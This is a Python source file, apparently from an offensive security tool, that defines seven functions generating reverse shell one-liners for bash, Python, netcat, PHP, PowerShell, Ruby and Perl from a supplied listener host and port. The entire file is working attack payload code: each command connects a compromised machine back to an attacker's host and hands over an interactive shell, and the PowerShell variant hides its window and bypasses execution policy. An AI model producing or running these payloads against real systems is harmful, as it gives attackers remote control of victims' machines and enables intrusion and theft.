# main/utils/generators.py

def generate_bash(lhost, lport):
    """Generates a bash reverse shell one-liner."""
    return f"bash -i >& /dev/tcp/{lhost}/{lport} 0>&1"

def generate_python(lhost, lport):
    """Generates a Python3 reverse shell one-liner."""
    return (
        "python3 -c 'import socket, subprocess, os; s = socket.socket(socket.AF_INET, socket.SOCK_STREAM); "
        f"s.connect((\"{lhost}\", {lport})); os.dup2(s.fileno(), 0); os.dup2(s.fileno(), 1); "
        "os.dup2(s.fileno(), 2); subprocess.call([\"/bin/sh\", \"-i\"]);'"
    )

def generate_nc(lhost, lport):
    """Generates a netcat reverse shell one-liner (requires netcat with -e)."""
    return f"nc -e /bin/sh {lhost} {lport}"

def generate_php(lhost, lport):
    """Generates a PHP reverse shell one-liner."""
    return (
        f"php -r '$sock=fsockopen(\"{lhost}\",{lport});exec(\"/bin/sh -i <&3 >&3 2>&3\");'"
    )

def generate_powershell(lhost, lport):
    """Generates a PowerShell reverse shell one-liner."""
    return (
        "powershell -NoP -NonI -W Hidden -Exec Bypass -Command "
        f"$client = New-Object System.Net.Sockets.TCPClient(\"{lhost}\",{lport});"
        "$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};"
        "while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;"
        "$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);"
        "$sendback = (iex $data 2>&1 | Out-String );"
        "$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';"
        "$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);"
        "$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush();};"
        "$client.Close();"
    )

def generate_ruby(lhost, lport):
    """Generates a Ruby reverse shell one-liner."""
    return (
        f"ruby -rsocket -e 'require \"socket\";exit if fork;c = TCPSocket.new(\"{lhost}\", {lport});"
        "while(cmd = c.gets);IO.popen(cmd, \"r\"){|io|c.print io.read}end'"
    )

def generate_perl(lhost, lport):
    """Generates a Perl reverse shell one-liner."""
    return (
        f"perl -e 'use Socket;$i=\"{lhost}\";$p={lport};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));"
        "if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");"
        "open(STDERR,\">&S\");exec(\"/bin/sh -i\");};'"
    )